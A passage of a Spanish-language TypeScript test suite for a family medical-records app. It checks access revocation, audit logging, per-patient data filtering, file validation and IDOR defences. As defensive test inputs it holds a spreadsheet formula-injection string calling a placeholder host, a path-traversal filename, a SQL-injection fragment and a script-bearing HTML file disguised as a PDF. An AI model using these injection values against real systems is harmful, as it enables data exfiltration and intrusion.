    //     El mismo ticket `pt1.…` sigue vigente 30 días y `cacheServidor` aún guarda `:v1`.
    filasAcceso = [
      filaAcceso({
        email: INVITADO_EMAIL,
        rol: 'LECTOR',
        estado: 'ACTIVO',
        pacientes_asignados: 'p_camila, p_mateo',
      }),
    ];
    versionAcceso = siguienteVersion(versionAcceso);

    expect(despacharPeticion({ idToken: ticket, accion: 'aplicar', payload: {} }, depsReales())).toEqual({
      ok: false,
      error: 'PERMISO_INSUFICIENTE',
    });
    const lecturaTrasDegradar = despacharPeticion(
      { idToken: ticket, accion: 'leerExpediente', payload: {} },
      depsReales(),
    );
    expect(lecturaTrasDegradar.ok).toBe(true);
    if (lecturaTrasDegradar.ok) {
      expect((lecturaTrasDegradar.data as { miAcceso: { rol: string } }).miAcceso.rol).toBe('LECTOR');
    }

    // 3 · El titular recorta el alcance quitando `p_mateo` (v2 -> v3)
    filasAcceso = [
      filaAcceso({
        email: INVITADO_EMAIL,
        rol: 'LECTOR',
        estado: 'ACTIVO',
        pacientes_asignados: 'p_camila',
      }),
    ];
    versionAcceso = siguienteVersion(versionAcceso);

    expect(
      despacharPeticion(
        { idToken: ticket, accion: 'consultar', payload: { pacienteId: 'p_mateo' } },
        depsReales(),
      ),
    ).toEqual({ ok: false, error: 'PERMISO_INSUFICIENTE' });

    // 4 · El titular revoca el acceso (v3 -> v4): el mismo ticket cae en ACCESO_DENEGADO al instante
    filasAcceso = [
      filaAcceso({
        email: INVITADO_EMAIL,
        rol: 'LECTOR',
        estado: 'REVOCADO',
        pacientes_asignados: 'p_camila',
      }),
    ];
    versionAcceso = siguienteVersion(versionAcceso);

    expect(
      despacharPeticion({ idToken: ticket, accion: 'leerExpediente', payload: {} }, depsReales()),
    ).toEqual({ ok: false, error: 'ACCESO_DENEGADO' });
  });
});

// ─────────────────────────────────────────────────────────────────────────────
// Fase 1 · Auditoría atribuida al actor real, Ley 1581 y `leerExpediente`
// ─────────────────────────────────────────────────────────────────────────────

describe('Fase 1 · atribución real en AUDITORIA y consentimiento Ley 1581', () => {
  it('atribuye siempre al actor autenticado y jamás al ejecutor del despliegue cuando hay actor', () => {
    const fila = construirFilaAuditoria({
      id: 'aud-0001',
      momento: '2026-11-23T12:00:00.000Z',
      emailActor: 'Familiar.Cuidador+tag@gmail.com',
      emailEjecutor: 'titular.dueno@gmail.com',
      accion: 'APLICAR',
      entidad: 'EXPEDIENTE',
      entidadId: '',
      resultado: 'OK',
      detalle: 'CITAS:1',
    });
    const enc = encabezadosDe('AUDITORIA')!;
    expect(fila[enc.indexOf('email')]).toBe('familiarcuidador@gmail.com');
    expect(fila[enc.indexOf('entidad')]).toBe('EXPEDIENTE');
    expect(fila[enc.indexOf('detalle')]).toBe('CITAS:1');
  });

  it('usa el correo del ejecutor solo en tareas de menú/disparador y neutraliza fórmulas en el detalle', () => {
    const fila = construirFilaAuditoria({
      id: 'aud-0002',
      momento: '2026-11-23T12:00:00.000Z',
      emailEjecutor: 'Titular.Menu@gmail.com',
      accion: 'INSTALAR',
      resultado: 'OK',
      detalle: '=IMPORTDATA("https://malo.invalid")',
    });
    const enc = encabezadosDe('AUDITORIA')!;
    expect(fila[enc.indexOf('email')]).toBe('titularmenu@gmail.com');
    expect(fila[enc.indexOf('detalle')]).toBe('\'=IMPORTDATA("https://malo.invalid")');
  });

  it('acota el detalle de consentimiento Ley 1581 a rol y etiqueta limpia de versión', () => {
    expect(detalleConsentimientoDatos({ versionAviso: '2026-11-v1' }, 'cuidador')).toBe(
      'rol=CUIDADOR aviso=2026-11-v1',
    );
    expect(
      detalleConsentimientoDatos({ versionAviso: '=IMPORTDATA("https://malo.invalid")' }, 'MIEMBRO'),
    ).toBe('rol=MIEMBRO aviso=' + VERSION_AVISO_DATOS);
  });
});

describe('Fase 1 · `leerExpediente` + `miAcceso` filtrado por `alcanza()`', () => {
  const filaDeTabla = (nombre: string, campos: Record<string, string>) =>
    encabezadosDe(nombre)!.map((c) => campos[c] ?? '');

  it('clasifica explícitamente las 22 pestañas del esquema y jamás expone CONFIG, ACCESO ni AUDITORIA en `tablas`', () => {
    const cubiertas = new Set([
      ...TABLAS_PROHIBIDAS,
      'PACIENTES',
      ...TABLAS_CLINICAS_POR_PACIENTE,
      ...TABLAS_CATALOGO_EXPEDIENTE,
    ]);
    expect([...cubiertas].sort()).toEqual([...NOMBRES_PESTANAS].sort());
  });

  it('entrega al invitado solo sus pacientes, mascotas a cargo y sus bajas lógicas, ocultando correos de CONFIG y filas ajenas', () => {
    const datosHoja: Record<string, unknown[][]> = {
      CONFIG: [
        filaDeTabla('CONFIG', {
          familia_id: 'fam-ejemplo-01',
          nombre_familia: 'Familia Ejemplo',
          email_titular: 'titular.privado@example.invalid',
          sucesor_email: 'sucesor.privado@example.invalid',
          version_esquema: '6',
        }),
      ],
      ACCESO: [
        filaDeTabla('ACCESO', {
          email: 'otro@example.invalid',
          rol: 'CUIDADOR',
          token_hash: 'secreto-sha256',
        }),
      ],
      AUDITORIA: [filaDeTabla('AUDITORIA', { id: 'aud-1', email: 'titular.privado@example.invalid' })],
      PACIENTES: [
        filaDeTabla('PACIENTES', { id: 'p_camila', tipo: 'HUMANO', nombre: 'Camila Ejemplo', activo: 'SI' }),
        filaDeTabla('PACIENTES', { id: 'p_mateo', tipo: 'HUMANO', nombre: 'Mateo Ejemplo', activo: 'SI' }),
        filaDeTabla('PACIENTES', { id: 'pet_luna', tipo: 'MASCOTA', nombre: 'Luna', activo: 'SI' }),
        filaDeTabla('PACIENTES', { id: 'pet_rocky', tipo: 'MASCOTA', nombre: 'Rocky', activo: 'SI' }),
      ],
      PERFIL_MASCOTA: [
        filaDeTabla('PERFIL_MASCOTA', { id: 'pm_1', paciente_id: 'pet_luna', responsable_id: 'p_camila' }),
        filaDeTabla('PERFIL_MASCOTA', { id: 'pm_2', paciente_id: 'pet_rocky', responsable_id: 'p_mateo' }),
      ],
      CITAS: [
        filaDeTabla('CITAS', { id: 'cita_cam_1', paciente_id: 'p_camila', titulo: 'Odontología' }),
        filaDeTabla('CITAS', { id: 'cita_cam_borrada', paciente_id: 'p_camila', titulo: 'Cancelada' }),
        // Baja lógica anexada sin repetir `paciente_id`, como hace `darDeBaja`
        filaDeTabla('CITAS', { id: 'cita_cam_borrada', borrado_en: '2026-11-20T10:00:00.000Z' }),
        filaDeTabla('CITAS', { id: 'cita_mat_1', paciente_id: 'p_mateo', titulo: 'Secreto Mateo' }),
        filaDeTabla('CITAS', { id: 'cita_mat_1', borrado_en: '2026-11-21T10:00:00.000Z' }),
      ],
      PESOS: [
        filaDeTabla('PESOS', { id: 'peso_luna', paciente_id: 'pet_luna', peso_kg: '12.4' }),
        filaDeTabla('PESOS', { id: 'peso_rocky', paciente_id: 'pet_rocky', peso_kg: '25.0' }),
      ],
      CATALOGO_VACUNAS: [filaDeTabla('CATALOGO_VACUNAS', { id: 'vac_1', especie: 'PERRO', vacuna: 'Rabia' })],
      DOMINIOS_AUTORIZADOS: [filaDeTabla('DOMINIOS_AUTORIZADOS', { id: 'dom_1', dominio: 'sura.com.co', activo: 'SI' })],
    };

    const accesoBase: Acceso = {
      email: 'camila.ejemplo@example.invalid',
      rol: 'MIEMBRO',
      estado: 'ACTIVO',
      alcanceTotal: false,
      pacientesPermitidos: ['p_camila'],
      pacientePropio: 'p_camila',
      version: 2,
    };
    const accesoConMascota = ampliarConMascotasACargo(accesoBase, [
      { id: 'pet_luna', responsableId: 'p_camila' },
      { id: 'pet_rocky', responsableId: 'p_mateo' },
    ]);

    const respuesta = armarExpedienteLeido(accesoConMascota, 14, (tabla) => datosHoja[tabla] ?? []);

    expect(respuesta.esquema).toBe(VERSION_ESQUEMA);
    expect(respuesta.revision).toBe(14);
    expect(respuesta.familia).toEqual({
      familiaId: 'fam-ejemplo-01',
      nombre: 'Familia Ejemplo',
    });
    expect(respuesta.miAcceso).toEqual({
      email: 'camila.ejemplo@example.invalid',
      rol: 'MIEMBRO',
      alcanceTotal: false,
      pacientesPermitidos: ['p_camila', 'pet_luna'],
      pacientePropio: 'p_camila',
    });

    // Tablas sensibles de sistema nunca salen
    expect(respuesta.tablas).not.toHaveProperty('CONFIG');
    expect(respuesta.tablas).not.toHaveProperty('ACCESO');
    expect(respuesta.tablas).not.toHaveProperty('AUDITORIA');

    // Ni un rastro de Mateo, Rocky, correos privados ni hashes en todo el JSON devuelto
    const serializado = JSON.stringify(respuesta);
    expect(serializado).not.toContain('p_mateo');
    expect(serializado).not.toContain('Mateo Ejemplo');
    expect(serializado).not.toContain('Secreto Mateo');
    expect(serializado).not.toContain('cita_mat_1');
    expect(serializado).not.toContain('pet_rocky');
    expect(serializado).not.toContain('titular.privado@example.invalid');
    expect(serializado).not.toContain('sucesor.privado@example.invalid');
    expect(serializado).not.toContain('secreto-sha256');

    // Sí incluye a Camila, su mascota Luna y la fila de baja lógica de `cita_cam_borrada`
    const colIdPac = encabezadosDe('PACIENTES')!.indexOf('id');
    expect(respuesta.tablas.PACIENTES.map((f) => f[colIdPac])).toEqual(['p_camila', 'pet_luna']);

    const colIdCita = encabezadosDe('CITAS')!.indexOf('id');
    expect(respuesta.tablas.CITAS.map((f) => f[colIdCita])).toEqual([
      'cita_cam_1',
      'cita_cam_borrada',
      'cita_cam_borrada',
    ]);

    const colIdPeso = encabezadosDe('PESOS')!.indexOf('id');
    expect(respuesta.tablas.PESOS.map((f) => f[colIdPeso])).toEqual(['peso_luna']);
    expect(respuesta.tablas.CATALOGO_VACUNAS).toHaveLength(1);
    expect(respuesta.tablas.DOMINIOS_AUTORIZADOS).toHaveLength(1);
  });
});

describe('Fase 2 · validación binaria, magic bytes, anti-IDOR y calendario', () => {
  it('limpiarBase64Documento rechaza cadenas que excedan 10 MB ANTES de decodificar', () => {
    expect(limpiarBase64Documento('')).toEqual({ ok: false, motivo: 'BASE64_VACIO' });
    expect(limpiarBase64Documento('no-es-base64!!!')).toEqual({
      ok: false,
      motivo: 'BASE64_MAL_FORMADO',
    });

    const gigante = 'A'.repeat(MAX_BASE64_CARACTERES + 8);
    expect(limpiarBase64Documento(gigante)).toEqual({
      ok: false,
      motivo: 'BASE64_DEMASIADO_GRANDE',
    });

    const pdfMinimo = Buffer.from('%PDF-1.7\n').toString('base64');
    expect(limpiarBase64Documento(`data:application/pdf;base64,${pdfMinimo}`)).toEqual({
      ok: true,
      base64: pdfMinimo,
    });
  });

  it('detectarMimePorMagicBytes y validarBinarioDocumento verifican cabeceras reales (con y sin signo)', () => {
    const pdf = new Uint8Array([0x25, 0x50, 0x44, 0x46, 0x2d, 0x31, 0x2e, 0x37]);
    const jpgSinSigno = new Uint8Array([0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10]);
    // En Apps Script `Utilities.base64Decode` devuelve bytes con signo (-128..127)
    const jpgConSignoGas = [-1, -40, -1, -32, 0, 16];
    const pngConSignoGas = [-119, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00];
    const webp = new Uint8Array([
      0x52, 0x49, 0x46, 0x46, 0x24, 0x00, 0x00, 0x00, 0x57, 0x45, 0x42, 0x50,
    ]);

    expect(detectarMimePorMagicBytes(pdf)).toBe('application/pdf');
    expect(detectarMimePorMagicBytes(jpgSinSigno)).toBe('image/jpeg');
    expect(detectarMimePorMagicBytes(jpgConSignoGas)).toBe('image/jpeg');
    expect(detectarMimePorMagicBytes(pngConSignoGas)).toBe('image/png');
    expect(detectarMimePorMagicBytes(webp)).toBe('image/webp');

    expect(validarBinarioDocumento(pdf, 'application/pdf')).toEqual({
      ok: true,
      mime: 'application/pdf',
      tamanoBytes: pdf.length,
    });

    // Ejecutable o HTML renombrado como .pdf: rechazado por magic bytes
    const htmlDisfrazado = Buffer.from('<!DOCTYPE html><script>alert(1)</script>');
    expect(validarBinarioDocumento(htmlDisfrazado, 'application/pdf')).toEqual({
      ok: false,
      motivo: 'MAGIC_BYTES_INVALIDOS',
    });

    // Imagen real declarada como PDF: rechazado por discordancia MIME vs cabecera
    expect(validarBinarioDocumento(jpgSinSigno, 'application/pdf')).toEqual({
      ok: false,
      motivo: 'MIME_NO_COINCIDE_CON_CONTENIDO',
    });

    // Supera el tope de 10 MB decodificados
    const demasiadoGrande = { length: MAX_DOCUMENTO_BYTES + 1, 0: 0x25, 1: 0x50, 2: 0x44, 3: 0x46, 4: 0x2d };
    expect(validarBinarioDocumento(demasiadoGrande, 'application/pdf')).toEqual({
      ok: false,
      motivo: 'ARCHIVO_DEMASIADO_GRANDE',
    });
  });

  it('sanitizarNombreArchivoDocumento neutraliza rutas relativas, caracteres de control y extensiones falsas', () => {
    expect(
      sanitizarNombreArchivoDocumento('../../etc/passwd\u0000\r\n.exe', 'application/pdf'),
    ).toBe('passwd.pdf');
    expect(sanitizarNombreArchivoDocumento('Orden_Lipidos.PDF', 'application/pdf')).toBe(
      'Orden_Lipidos.pdf',
    );
    const larguisimo = 'A'.repeat(200) + '.png';
    const limpio = sanitizarNombreArchivoDocumento(larguisimo, 'image/png');
    expect(limpio.length).toBeLessThanOrEqual(120);
    expect(limpio.endsWith('.png')).toBe(true);
    expect(sanitizarSegmentoCarpetaDrive("../p_ana' OR 1=1", 'paciente')).not.toContain("'");
  });

  it('resolverDocumentoAutorizado impide IDOR por fileId arbitrario, cruce de paciente y baja lógica', () => {
    const enc = encabezadosDe('DOCUMENTOS')!;
    const filaDoc = (valores: Record<string, string>) => enc.map((c) => valores[c] ?? '');

    const filas = [
      filaDoc({
        id: 'doc_ana_1',
        paciente_id: 'p_ana',
        titulo: 'hemograma.pdf',
        archivo_drive_id: 'drive_privado_ana_01',
        mime: 'application/pdf',
      }),
      filaDoc({
        id: 'doc_juan_1',
        paciente_id: 'p_juan',
        titulo: 'historia_juan.pdf',
        archivo_drive_id: 'drive_privado_juan_99',
        mime: 'application/pdf',
      }),
      filaDoc({
        id: 'doc_ana_borrado',
        paciente_id: 'p_ana',
        titulo: 'viejo.pdf',
        archivo_drive_id: 'drive_viejo_02',
        mime: 'application/pdf',
      }),
      // Baja lógica posterior sobre `doc_ana_borrado`
      filaDoc({
        id: 'doc_ana_borrado',
        borrado_en: '2026-09-01T10:00:00.000Z',
      }),
    ];

    // 1. Lector de `p_ana` puede abrir el documento vigente de `p_ana`
    const okAna = resolverDocumentoAutorizado(
      ACCESO_LECTOR,
      { idDocumento: 'doc_ana_1', pacienteId: 'p_ana' },
      filas,
      enc,
    );
    expect(okAna).toEqual({
      ok: true,
      documento: {
        idDocumento: 'doc_ana_1',
        pacienteId: 'p_ana',
        archivoDriveId: 'drive_privado_ana_01',
        nombreArchivo: 'hemograma.pdf',
        mime: 'application/pdf',
      },
    });

    // 2. Intento IDOR enviando solo un `archivoDriveId` arbitrario sin `idDocumento`
    expect(
      resolverDocumentoAutorizado(
        ACCESO_LECTOR,
        { archivoDriveId: 'drive_privado_juan_99' },
        filas,
        enc,
      ),
    ).toEqual({ ok: false, error: 'ERROR_PAYLOAD' });

    // 3. Intento IDOR pidiendo un documento real de otro paciente fuera de alcance
    expect(
      resolverDocumentoAutorizado(
        ACCESO_LECTOR,
        { idDocumento: 'doc_juan_1', pacienteId: 'p_juan' },
        filas,
        enc,
      ),
    ).toEqual({ ok: false, error: 'PERMISO_INSUFICIENTE' });

    // 4. Intento IDOR cruzando `idDocumento` permitido con `archivoDriveId` ajeno
    expect(
      resolverDocumentoAutorizado(
        ACCESO_LECTOR,
        {
          idDocumento: 'doc_ana_1',
          pacienteId: 'p_ana',
          archivoDriveId: 'drive_privado_juan_99',
        },
        filas,
        enc,
      ),
    ).toEqual({ ok: false, error: 'PERMISO_INSUFICIENTE' });

    // 5. Documento dado de baja lógica no se puede descargar
    expect(
      resolverDocumentoAutorizado(
        ACCESO_TITULAR,
        { idDocumento: 'doc_ana_borrado', pacienteId: 'p_ana' },
        filas,
        enc,
      ),
    ).toEqual({ ok: false, error: 'ERROR_PAYLOAD' });
  });

  it('prepararEventoCalendarioCita conserva hora local America/Bogota sin desplazar huso', () => {
    const r = prepararEventoCalendarioCita({
      citaId: 'appt-01',
      pacienteId: 'p_ana',
      programadaEn: '2026-10-15T14:30',
      especialidad: 'Cardiología',
      profesional: 'Dra. Ejemplo',
      institucion: 'Clínica Ejemplo Norte',
      motivo: 'Control anual',
      nombrePaciente: 'Ana Ejemplo',
    });
    expect(r.ok).toBe(true);
    if (!r.ok) return;
    expect(r.evento.cuerpo.start).toEqual({
      dateTime: '2026-10-15T14:30:00',
      timeZone: 'America/Bogota',
    });
    expect(r.evento.cuerpo.end).toEqual({
      dateTime: '2026-10-15T15:00:00',
      timeZone: 'America/Bogota',
    });
    expect(r.evento.cuerpo.summary).toBe('Cita médica · Cardiología · Ana Ejemplo');
    expect(r.evento.cuerpo.reminders.overrides).toEqual([
      { method: 'popup', minutes: 1440 },
      { method: 'popup', minutes: 120 },
    ]);
  });

  it('prepararEventoCalendarioCita estructura consultorio, direccion y cups sin duplicar', () => {
    const r = prepararEventoCalendarioCita({
      citaId: 'appt-02',
      pacienteId: 'p_ana',
      programadaEn: '2026-11-18T10:00',
      especialidad: 'Oftalmología',
      profesional: 'Dr. Carlos Ejemplo',
      institucion: 'Centro Médico Norte',
      consultorio: '305 Torre B',
      direccion: 'Calle 100 # 15-20',
      cups: '890202',
      motivo: 'Control anual',
      notas: 'Llegar 20 min antes.',
      nombrePaciente: 'Ana Ejemplo',
    });
    expect(r.ok).toBe(true);
    if (!r.ok) return;
    expect(r.evento.cuerpo.location).toBe(
      'Centro Médico Norte · Calle 100 # 15-20 · Consultorio 305 Torre B',
    );
    expect(r.evento.cuerpo.description).toContain('Consultorio: 305 Torre B');
    expect(r.evento.cuerpo.description).toContain('Dirección: Calle 100 # 15-20');
    expect(r.evento.cuerpo.description).toContain('CUPS: 890202');
    expect(r.evento.cuerpo.reminders.overrides).toEqual([
      { method: 'popup', minutes: 1440 },
      { method: 'popup', minutes: 120 },
    ]);
  });
});
